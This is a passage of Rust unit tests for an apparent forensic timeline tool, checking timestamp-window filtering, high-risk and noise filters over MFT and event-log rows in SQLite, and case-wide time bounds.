        // Row 4: Created in 2020, LastRecordChange0x10 on 2026-11-26 -> MUST match 2026-11-26!
        conn.execute(
            "INSERT INTO rows (row_num, created0x10, lastmodified0x10, lastaccess0x10, lastrecordchange0x10, filename)
             VALUES (4, '2020-01-01 00:00:00', '2020-01-02 00:00:00', '2020-01-03 00:00:00', '2026-11-26 23:55:00', 'mft_change.bin')",
            [],
        )
        .unwrap();

        // Simulate _row_time having been normalized only on Created0x10 (all in 2020)
        for rn in 1_i64..=4 {
            conn.execute(
                "INSERT INTO _row_time (row_num, epoch_ms, utc_text, source_text, parse_status)
                 VALUES (?1, ?2, '2020-01-01T00:00:00Z', '2020-01-01 00:00:00', 'parsed')",
                rusqlite::params![rn, old_epoch],
            )
            .unwrap();
        }

        // Default (`include_access_time = false`) excludes AccessTime-only row 2 and returns [1, 4].
        let (ids, total) = find_matching_timeline_rows_bounded(
            &conn,
            &[],
            &cols,
            Some(nov26_start),
            Some(nov26_end),
            None,
        )
        .unwrap();
        assert_eq!(total, Some(2));
        assert_eq!(ids, vec![1, 4], "default must exclude AccessTime-only hit row 2");

        // With `include_access_time = true`, row 2 is also matched ([1, 2, 4]).
        let include_atime_opts = TimelineFilterOptions {
            include_access_time: true,
            ..Default::default()
        };
        let (ids_with_atime, total_with_atime) = find_matching_timeline_rows_bounded_with_options(
            &conn,
            &[],
            &cols,
            Some(nov26_start),
            Some(nov26_end),
            None,
            &include_atime_opts,
        )
        .unwrap();
        assert_eq!(total_with_atime, Some(3));
        assert_eq!(ids_with_atime, vec![1, 2, 4], "include_access_time=true must include Modified, Accessed, and LastRecordChange hits");

        let (events, extracted_total) = extract_correlated_events_for_rows_windowed_with_options(
            &conn,
            &cols,
            &ids_with_atime,
            "MFT.csv",
            "C:/cases/MFT.csv",
            Some(nov26_start),
            Some(nov26_end),
            None,
            &include_atime_opts,
        );
        assert_eq!(extracted_total, 3);
        assert_eq!(events.len(), 3);
        assert_eq!(events[0].utc_text.as_deref(), Some("2026-11-26T14:22:00Z"));
        assert_eq!(events[1].utc_text.as_deref(), Some("2026-11-26T23:10:00Z"));
        assert_eq!(events[2].utc_text.as_deref(), Some("2026-11-26T23:55:00Z"));
    }

    #[test]
    fn test_fse_high_risk_only_and_noise_suppression_filters() {
        let conn = Connection::open_in_memory().unwrap();
        let cols = vec![
            ColumnMeta { sql_name: "lastmodified".into(), original_name: "ModificationTime".into(), col_index: 0, inferred_type: "timestamp".into() },
            ColumnMeta { sql_name: "lastaccess".into(), original_name: "AccessTime".into(), col_index: 1, inferred_type: "timestamp".into() },
            ColumnMeta { sql_name: "fullpath".into(), original_name: "FullPath".into(), col_index: 2, inferred_type: "text".into() },
            ColumnMeta { sql_name: "norm_noise".into(), original_name: "norm_noise".into(), col_index: 3, inferred_type: "text".into() },
        ];
        db::create_schema(&conn, &cols).unwrap();
        conn.execute(
            "INSERT INTO rows (row_num, lastmodified, lastaccess, fullpath, norm_noise) VALUES
             (1, '2026-11-30 12:00:00', '2026-11-30 12:00:00', '/usr/share/doc/readme.txt', NULL),
             (2, '2026-11-30 12:05:00', '2026-11-30 12:05:00', '/var/cache/salt/minion/payload.sh', NULL),
             (3, '2026-11-30 12:10:00', '2026-11-30 12:10:00', '/etc/cron.d/backdoor', 'heartbeat:cron')",
            [],
        ).unwrap();

        let t0 = 1_795_996_800_000_i64; // 2026-11-30T00:00:00Z
        let t1 = 1_796_083_199_999_i64; // 2026-11-30T23:59:59.999Z
        let opts = TimelineFilterOptions {
            include_access_time: false,
            fse_high_risk_only: true,
            hide_benign_noise: true,
        };
        let (ids, _) = find_matching_timeline_rows_bounded_with_options(&conn, &[], &cols, Some(t0), Some(t1), None, &opts).unwrap();
        assert_eq!(ids, vec![2], "only high-risk non-noise row 2 should match");

        let opts_with_noise = TimelineFilterOptions {
            hide_benign_noise: false,
            ..opts
        };
        let (ids2, _) = find_matching_timeline_rows_bounded_with_options(&conn, &[], &cols, Some(t0), Some(t1), None, &opts_with_noise).unwrap();
        assert_eq!(ids2, vec![2, 3]);
    }

    #[test]
    fn test_compute_case_time_bounds_reads_true_min_max_across_all_files_and_macb_cols() {
        let temp_dir = std::env::temp_dir().join(format!("lp_case_bounds_test_{}", std::process::id()));
        let _ = std::fs::create_dir_all(&temp_dir);
        let db1_path = temp_dir.join("evtx.sqlite");
        let db2_path = temp_dir.join("mft.sqlite");
        let _ = std::fs::remove_file(&db1_path);
        let _ = std::fs::remove_file(&db2_path);

        {
            let conn = Connection::open(&db1_path).unwrap();
            let cols = vec![ColumnMeta {
                sql_name: "ts".to_string(),
                original_name: "TimeCreated".to_string(),
                col_index: 0,
                inferred_type: "timestamp".to_string(),
            }];
            db::create_schema(&conn, &cols).unwrap();
            db::create_row_time_table(&conn).unwrap();
            conn.execute("INSERT INTO rows (row_num, ts) VALUES (1, '2026-11-26 00:10:00')", []).unwrap();
            conn.execute("INSERT INTO _row_time (row_num, epoch_ms, utc_text, source_text, parse_status) VALUES (1, 1795651800000, '2026-11-26T00:10:00Z', '2026-11-26 00:10:00', 'parsed')", []).unwrap();
        }
        {
            let conn = Connection::open(&db2_path).unwrap();
            let cols = vec![
                ColumnMeta { sql_name: "created0x10".to_string(), original_name: "Created0x10".to_string(), col_index: 0, inferred_type: "timestamp".to_string() },
                ColumnMeta { sql_name: "lastmodified0x10".to_string(), original_name: "LastModified0x10".to_string(), col_index: 1, inferred_type: "timestamp".to_string() },
            ];
            db::create_schema(&conn, &cols).unwrap();
            conn.execute("INSERT INTO rows (row_num, created0x10, lastmodified0x10) VALUES (1, '2026-11-26 01:00:00', '2026-11-28 19:45:00')", []).unwrap();
        }

        let files = vec![
            FileTarget { path: "evtx.csv".to_string(), sheet: None, cache_db_path: Some(db1_path.to_string_lossy().to_string()) },
            FileTarget { path: "mft.csv".to_string(), sheet: None, cache_db_path: Some(db2_path.to_string_lossy().to_string()) },
        ];
        let bounds = compute_case_time_bounds(&files);
        assert_eq!(bounds.files_with_timestamps, 2);
        assert_eq!(bounds.min_epoch_ms, Some(1_795_651_800_000)); // 2026-11-26T00:10:00Z
        assert_eq!(bounds.max_epoch_ms, Some(1_795_895_100_000)); // 2026-11-28T19:45:00Z

        let _ = std::fs::remove_dir_all(&temp_dir);
    }
}

